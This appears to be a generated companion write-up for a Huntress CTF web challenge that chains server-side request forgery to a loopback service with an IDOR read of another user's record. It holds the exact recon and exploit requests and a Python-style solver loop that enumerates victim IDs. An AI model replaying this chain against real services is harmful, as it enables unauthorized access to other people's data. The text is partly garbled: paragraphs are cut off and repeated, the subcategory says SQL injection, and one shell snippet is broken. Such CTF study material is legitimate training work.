# Internal Affairs — Web Exploitation (web track day 27, event Day 29)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-52248597FBF6DF72`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-29/web-day-27-internal-affairs.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-29/web-day-27-internal-affairs.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

The prompt is the same on all three modes: Two service boundaries, one hallway. Use the public fetch to knock on the internal door, then borrow somebody else's records on the way out. That is a plain-language description of the chain: "two service boundaries" = the public app plus an internal service; "public fetch … knock on the internal door" = SSRF; "borrow somebody else's records" = IDOR. What is delivered. Nothing to download. The start response carries targets[] — one target URL for the base and Time Trial, five for the Mastery. Each URL is a one-off host under .2026.huntress.ctf.games. The questions. One kind of question, repeated per target: Each proof-N maps to the target with the same index. The expected answer is a string of the form proof_ + 32 lowercase hex digits (the hex is a v4-UUID shape: 13th nibble 4, 17th in 8–b). It is read verbatim off the exploited target and submi

## Concept

The prompt is the same on all three modes: Two service boundaries, one hallway. Use the public fetch to knock on the internal door, then borrow somebody else's records on the way out. That is a plain-language description of the chain: "two service boundaries" = the public app plus an internal service; "public fetch … knock on the internal door" = SSRF; "borrow somebody else's records" = IDOR. What is delivered. Nothing to download. The start response carries targets[] — one target URL for the base and Time Trial, five for the Mastery. Each URL is a one-off host under .2026.huntress.ctf.games. The questions. One kind of question, repeated per target: Each proof-N maps to the target with the same index. The expected answer is a string of the form proof_ + 32 lowercase hex digits (the hex is a v4-UUID shape: 13th nibble 4, 17th in 8–b). It is read verbatim off the exploited target and submi

## Objective

Reproduce the documented solution for Internal Affairs — Web Exploitation (web track day 27, event Day 29) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Reconnaissance (GET only, from the target's own bytes)
- 3. The exploit, by hand
- 3. The exploit, by hand (command 2)
- 3. The exploit, by hand (command 3)

## Tools

python, file, git

## Phases

### recon: 2. Reconnaissance (GET only, from the target's own bytes)

The app advertises its own structure. Three JSON endpoints give every moving piece (values below are from our base variant and change per variant — see §5): What each one tells you: /api/clues names the SSRF endpoint (feature_route), your own identity (current_role = analyst), and the directory/topology routes. service_pattern: "server-side case fetch" is the author confirming the feature fetches a URL server-side. /api/topology hands you the internal service's base URL — http://127.0.0.1:8080/s

Documented artifact:
GET /                -> HTML landing page (Ktor app)
GET /robots.txt      -> boilerplate content-signals text (no clue)
GET /api/clues       -> {"framework":"Ktor","feature_route":"/submit-90943c",
                         "case_directory_route":"/api/cases","topology_route":"/api/topology",
                         "current_role":"analyst","service_pattern":"server-side case fetch"}
GET /api/topology    -> {"case_service":"http://127.0.0.1:8080/status-8f4309","network":"loopback"}
GET /api/cases       -> {"cases":[{"id":4334,"owner":"analyst"},{"id":11581,"owner":"executive"}]}
GET /submit-90943c   -> 400 {"error":"target_required","query_parameter":"target"}

**Expected:** returns 400 target_required and, helpfully, names the query parameter the feature expects: target.

### exploitation: 3. The exploit, by hand

The chain is three logical steps and, once recon is done, one request. Step 1 — prove the fetch is server-side (SSRF works). Point target at the app itself through loopback. The outer app is public, but if the server fetches the URL for you, loopback resolves: Step 2 — find the internal service's object shape. The topology base alone is not a route, and the id is a query parameter, not a path segment. Only ?id= works: So the internal service answers at ?id=. Fetching your own case returns the re

Documented artifact:
GET /submit-90943c?target=http%3A%2F%2F127.0.0.1%3A8080%2F
    -> 200, returns the app's own landing-page HTML (127.0.0.1:8080 is the app itself, so the loopback
       root resolves; proof the server, not your browser, dereferenced the URL)

**Expected:** returns the record but no proof — the proof is the payoff for reaching a record you are not authorized to see.

### exploitation: 3. The exploit, by hand (command 2)

The chain is three logical steps and, once recon is done, one request. Step 1 — prove the fetch is server-side (SSRF works). Point target at the app itself through loopback. The outer app is public, but if the server fetches the URL for you, loopback resolves: Step 2 — find the internal service's object shape. The topology base alone is not a route, and the id is a query parameter, not a path segment. Only ?id= works: So the internal service answers at ?id=. Fetching your own case returns the re

Documented artifact:
GET /submit-90943c?target=http://127.0.0.1:8080/status-8f4309/11581   -> 404 not_found   (path form)
GET /submit-90943c?target=http://127.0.0.1:8080/status-8f4309?case=11581 -> 404 not_found (wrong param)
GET /submit-90943c?target=http://127.0.0.1:8080/status-8f4309?id=4334  -> 200 {"ok":true,"case":{"id":4334,"owner":"analyst"}}   (your own case; no proof)

**Expected:** returns the record but no proof — the proof is the payoff for reaching a record you are not authorized to see.

### exploitation: 3. The exploit, by hand (command 3)

The chain is three logical steps and, once recon is done, one request. Step 1 — prove the fetch is server-side (SSRF works). Point target at the app itself through loopback. The outer app is public, but if the server fetches the URL for you, loopback resolves: Step 2 — find the internal service's object shape. The topology base alone is not a route, and the id is a query parameter, not a path segment. Only ?id= works: So the internal service answers at ?id=. Fetching your own case returns the re

Documented artifact:
GET /submit-90943c?target=http://127.0.0.1:8080/status-8f4309?id=11581
    -> 200 {"ok":true,"effect":"ssrf_then_object_authorization","evidence":"proof_"}

**Expected:** returns the record but no proof — the proof is the payoff for reaching a record you are not authorized to see.

### exploitation: 4. How the solver does it

There is no shipped, registered Web solver for this lane. The Web lane is toolkit-guarded: Layer 1 (tools/web_open.py) starts every web attempt at the release and runs the generic proof hunter solvers/web/proof_hunt.py (solve_targets(targets, ctx)), which GETs its way through a fixed ladder of recon → payoff waves (backup exposure, IDOR, SQLi, LFI, route guessing, SSTI, cmdi, JWT, SSRF, exposed-file and a handful of narrow POST contract readers), keeping only a value that matches the judged proo

```python
# solvers/web/d29_internal_affairs.py  (solve(target))
clues  = GET /api/clues            # feature_route, current_role (used from here)
topo   = GET /api/topology         # case_service  (internal loopback base)
cases  = GET /api/cases            # list of {id, owner}
param  = GET  -> 400 body's "query_parameter"   # the SSRF slot name (default "target")
victims = [c.id for c in cases if c.owner != current_role]
for vid in victims:
    for fetch in (f"{case_service}?id={vid}", f"{case_service}/{vid}", f"{case_service}?case={vid}"):
        r = GET f"{feature_route}?{param}={quote(fetch, safe='')}"
        if m := re.search(r"proof_[0-9a-fA-F]{32}", r.text): return m.group(0)
```

**Expected:** returns None.

### analysis: 8. Reproduce offline

The live targets are gone (one-off hosts, expired; do not contact them), so this is a replay of the method* and a re-read of the saved evidence. Use the repo venv, and copy any saved attempt to /tmp before touching it so no tool rewrites it in place. Re-read the recon and exploit the agents captured (bodies are base64 in the logs): See what the shipped hunter did and why it stopped: Confirm the mode mapping and submitted verdicts: The driver itself (solvers/web/d29_internal_affairs.py) is varian

```bash
cd ~/huntress-ctf
D=challenges/day-27/web-exploitation-day-27-internal-affairs
.venv/bin/python - ", e.get("status"), str(b)[:200])
PY
```

### analysis: 8. Reproduce offline (command 2)

The live targets are gone (one-off hosts, expired; do not contact them), so this is a replay of the method* and a re-read of the saved evidence. Use the repo venv, and copy any saved attempt to /tmp before touching it so no tool rewrites it in place. Re-read the recon and exploit the agents captured (bodies are base64 in the logs): See what the shipped hunter did and why it stopped: Confirm the mode mapping and submitted verdicts: The driver itself (solvers/web/d29_internal_affairs.py) is varian

```bash
.venv/bin/python -c "import json;[print(json.loads(l).get('where'), json.loads(l).get('requests'), json.loads(l).get('stopped')) for l in open('$D/web_l1/proof_hunt.jsonl')]"
.venv/bin/python -c "import json;d=json.loads(open('$D/web_l1/proof_hunt.jsonl').read());print(d['refused'][:8])"
```

### analysis: 8. Reproduce offline (command 3)

The live targets are gone (one-off hosts, expired; do not contact them), so this is a replay of the method* and a re-read of the saved evidence. Use the repo venv, and copy any saved attempt to /tmp before touching it so no tool rewrites it in place. Re-read the recon and exploit the agents captured (bodies are base64 in the logs): See what the shipped hunter did and why it stopped: Confirm the mode mapping and submitted verdicts: The driver itself (solvers/web/d29_internal_affairs.py) is varian

```bash
for m in . time_trial mastery; do echo "== $m =="; cat "$D/$m/verdicts.jsonl" 2>/dev/null; done
.venv/bin/python -c "import json;d=json.load(open('$D/mastery/start.json'));print([(q['id'],q['set'],t['url'][:30]) for q,t in zip(d['questions'],d['targets'])])"
```

## Lessons Learned

- The generic hunter spent ~4 s and 32–83 requests on the wrong classes. It read the recon endpoints
- Don't assume POST. Layer 1's ssrf_body.py looked only for a POST-body SSRF contract and bailed.
- The base/Time Trial reward is one request once recon is done. Almost all of the ~5 minutes behind our
- One note on the base read: by the time helper-2 tried the victim record on the base variant, the

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-29/web-day-27-internal-affairs.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-29/web-day-27-internal-affairs.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
